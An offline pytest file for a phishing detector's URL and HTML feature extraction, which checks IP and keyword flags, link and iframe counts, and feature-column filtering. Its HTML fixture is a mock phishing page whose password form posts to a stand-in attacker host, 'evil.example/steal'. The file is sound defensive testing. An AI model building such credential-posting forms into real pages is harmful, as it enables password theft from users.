"""Offline tests for feature extraction (no network access needed)."""

import pandas as pd

from backend.feature_extractor import extract_features
from backend.html_analyzer import analyze_html
from ml import features


def test_url_features_detect_ip_and_keywords():
    feats = extract_features("http://192.168.0.5/secure-login/verify")
    assert feats["has_ip"] == 1
    assert feats["https"] == 0
    assert feats["suspicious_keyword_count"] >= 2   # "secure", "login", "verify"


def test_url_features_https_and_no_ip():
    feats = extract_features("https://example.com/")
    assert feats["has_ip"] == 0
    assert feats["https"] == 1


SAMPLE_HTML = """
<html><body>
  <form action="https://evil.example/steal" method="post">
    <input type="password" name="pw">
    <input type="hidden" name="s" value="1">
  </form>
  <a href="https://other.example/a">x</a>
  <a href="/local">y</a>
  <iframe src="https://frame.example"></iframe>
</body></html>
"""


def test_html_analyzer_counts_links_and_externals():
    result = analyze_html(SAMPLE_HTML, "https://bank.example/login")
    assert result["links_count"] == 2
    assert result["external_links_count"] == 1          # only the other.example link
    assert result["password_fields_count"] == 1
    assert result["iframes_count"] == 1
    assert len(result["external_form_actions"]) == 1


def test_html_features_external_link_ratio():
    feats = features._html_features(SAMPLE_HTML, "https://bank.example/login")
    assert feats["external_link_ratio"] == 0.5          # 1 external of 2 links
    assert feats["external_form_actions_count"] == 1


def test_feature_columns_drop_artifacts_and_metadata():
    frame = pd.DataFrame([{
        "has_ip": 0, "url_length": 10, "path_length": 5, "https": 1,
        "label": 1, "first_seen": "2026-12-20", "url": "http://x",
    }])
    cols = features.feature_columns(frame)
    assert "https" not in cols          # scheme artifact
    assert "url_length" not in cols     # length artifact (homepage vs deep link)
    assert "path_length" not in cols    # length artifact
    assert "label" not in cols
    assert "first_seen" not in cols
    assert "url" not in cols
    assert "has_ip" in cols             # length-independent signal is kept
